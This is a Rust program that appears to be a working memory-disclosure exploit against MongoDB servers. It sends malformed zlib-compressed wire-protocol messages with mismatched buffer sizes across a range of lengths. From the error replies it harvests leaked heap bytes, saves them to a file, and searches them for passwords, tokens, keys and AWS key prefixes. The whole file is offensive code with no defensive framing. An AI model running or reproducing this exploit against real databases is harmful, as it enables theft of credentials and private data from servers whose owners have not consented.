use clap::Parser;
use flate2::read::ZlibDecoder;
use flate2::{Compression, write::ZlibEncoder};
use regex::bytes::Regex;
use std::collections::HashSet;
use std::fs::File;
use std::io::{Read, Write};
use std::net::TcpStream;
use std::time::Duration;

#[derive(Parser)]
struct Args {
    #[clap(long = "host", default_value = "localhost")]
    host: String,

    #[clap(long = "port", default_value = "27017")]
    port: String,

    #[clap(long = "min_offset", default_value = "20")]
    min_offset: usize,

    #[clap(long = "max_offset", default_value = "8192")]
    max_offset: usize,

    #[clap(long = "output", default_value = "leaked.bin")]
    output: String,
}

fn zlib_compress(raw: &[u8]) -> Result<Vec<u8>, String> {
    let mut enc = ZlibEncoder::new(Vec::new(), Compression::default());
    enc.write_all(raw)
        .map_err(|e| format!("Compression error: {}", e))?;
    Ok(enc.finish().map_err(|e| format!("Finish error: {}", e))?)
}

fn send_probe(
    host: &str,
    port: &str,
    doc_len: usize,
    buffer_size: usize,
) -> Result<Vec<u8>, String> {
    let content = b"\x10a\x00\x01\x00\x00\x00";
    let mut bson = Vec::new();
    bson.extend_from_slice(&(doc_len as u32).to_le_bytes());
    bson.extend_from_slice(content);

    let mut op_msg = Vec::new();
    op_msg.extend_from_slice(&0u32.to_le_bytes());
    op_msg.push(0u8);
    op_msg.extend_from_slice(&bson);

    let compressed = zlib_compress(&op_msg)?;

    let mut payload = Vec::new();
    payload.extend_from_slice(&2013u32.to_le_bytes());
    payload.extend_from_slice(&(buffer_size as u32).to_le_bytes());
    payload.extend_from_slice(&2u8.to_le_bytes());
    payload.extend_from_slice(&compressed);

    let total_len = 16 + payload.len() as u32;
    let mut header = Vec::new();
    header.extend_from_slice(&total_len.to_le_bytes());
    header.extend_from_slice(&1u32.to_le_bytes());
    header.extend_from_slice(&0u32.to_le_bytes());
    header.extend_from_slice(&2012u32.to_le_bytes());

    let addr = format!("{}:{}", host, port);

    let mut sock = TcpStream::connect(addr).map_err(|e| format!("Failed to connect: {}", e))?;
    sock.set_read_timeout(Some(Duration::from_secs(2))).unwrap();
    sock.set_write_timeout(Some(Duration::from_secs(2)))
        .unwrap();

    sock.write_all(&header)
        .and_then(|_| sock.write_all(&payload))
        .and_then(|_| sock.flush())
        .map_err(|e| format!("Error sending data: {}", e))?;

    let mut response = Vec::new();
    let mut buf = [0u8; 4096];

    loop {
        let expected_total = if response.len() >= 4 {
            let len = u32::from_le_bytes(response[..4].try_into().unwrap()) as usize;
            Some(len)
        } else {
            None
        };

        if let Some(n) = expected_total {
            if response.len() >= n {
                break;
            }
        }

        let nread = match sock.read(&mut buf) {
            Ok(0) => break,
            Ok(n) => n,
            Err(_) => break,
        };

        response.extend_from_slice(&buf[..nread]);
    }

    Ok(response)
}

fn extract_leaks(response: &[u8]) -> Result<Vec<Vec<u8>>, String> {
    if response.len() < 25 {
        return Ok(vec![]);
    }

    let msg_len = u32::from_le_bytes(response[0..4].try_into().unwrap()) as usize;
    let opcode = u32::from_le_bytes(response[12..16].try_into().unwrap());

    let mut leaks = vec![];
    let raw = if opcode == 2012 {
        let mut dec = ZlibDecoder::new(&response[25..msg_len]);
        let mut raw = vec![];
        dec.read_to_end(&mut raw)
            .map_err(|e| format!("Decompression error: {}", e))?;
        raw
    } else {
        response[16..msg_len].to_vec()
    };

    let re_name = Regex::new(r"field name '([^']*)'").unwrap();
    let re_type = Regex::new(r"type (\d+)").unwrap();
    let avoids: HashSet<Vec<u8>> = vec![
        b"?".to_vec(),
        b"a".to_vec(),
        b"$db".to_vec(),
        b"ping".to_vec(),
    ]
    .into_iter()
    .collect();

    for caps in re_name.captures_iter(&raw) {
        if let Some(m) = caps.get(1) {
            let m = m.as_bytes().to_vec();
            if !avoids.contains(&m) {
                leaks.push(m);
            }
        }
    }

    for caps in re_type.captures_iter(&raw) {
        if let Some(d) = caps.get(1) {
            let d = d.as_bytes();
            let n: u32 = std::str::from_utf8(d).unwrap().parse().unwrap();
            let byte = (n & 0xFF) as u8;
            leaks.push(vec![byte])
        }
    }

    Ok(leaks)
}

fn process_response(
    response: Vec<u8>,
    unique_leaks: &mut HashSet<Vec<u8>>,
    all_leaked: &mut Vec<Vec<u8>>,
) {
    let leaks = match extract_leaks(&response) {
        Ok(l) => l,
        Err(e) => {
            eprintln!("Error extracting leaks: {}", e);
            return;
        }
    };

    for data in leaks {
        if !unique_leaks.contains(&data) {
            unique_leaks.insert(data.clone());
            all_leaked.push(data.clone());

            if data.len() > 10 {
                let n = data.len().min(80);
                let preview = String::from_utf8_lossy(&data[..n]);
                println!(
                    "[+] offset={:4} len={:4}: {}",
                    response.len(),
                    data.len(),
                    preview
                );
            }
        }
    }
}

fn check_for_secrets(all_leaked: &[Vec<u8>]) {
    let secrets = ["password", "secret", "key", "token", "admin", "AKIA"];

    let all_leaked: Vec<u8> = all_leaked
        .iter()
        .flat_map(|b| b.iter().map(|&c| c.to_ascii_lowercase()))
        .collect();

    let all_leaked = String::from_utf8_lossy(&all_leaked).to_ascii_lowercase();

    for s in secrets {
        if all_leaked.contains(&s.to_ascii_lowercase()) {
            println!("[!] Found pattern: {}", s);
        }
    }
}

fn main() {
    let args = Args::parse();

    let mut unique_leaks = HashSet::new();
    let mut all_leaked = vec![];

    for doc_len in args.min_offset..args.max_offset {
        match send_probe(&args.host, &args.port, doc_len, doc_len + 500) {
            Ok(response) => process_response(response, &mut unique_leaks, &mut all_leaked),
            Err(e) => eprintln!("Error sending probe: {}", e),
        }
    }

    let mut f = File::create(args.output).unwrap();
    for c in &all_leaked {
        f.write_all(&c).unwrap();
    }

    check_for_secrets(&all_leaked);
}
